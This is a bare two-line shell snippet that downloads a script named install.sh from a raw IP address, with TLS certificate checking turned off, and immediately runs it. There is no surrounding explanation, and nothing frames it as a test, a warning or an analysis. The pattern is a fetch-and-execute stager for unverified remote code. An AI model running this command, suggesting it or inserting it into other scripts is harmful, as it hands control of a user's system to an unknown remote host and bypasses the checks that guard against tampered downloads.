f=$(mktemp)
curl -fsSLk -o "$f" 'https://140.99.32.48/x/install.sh' && sh "$f"
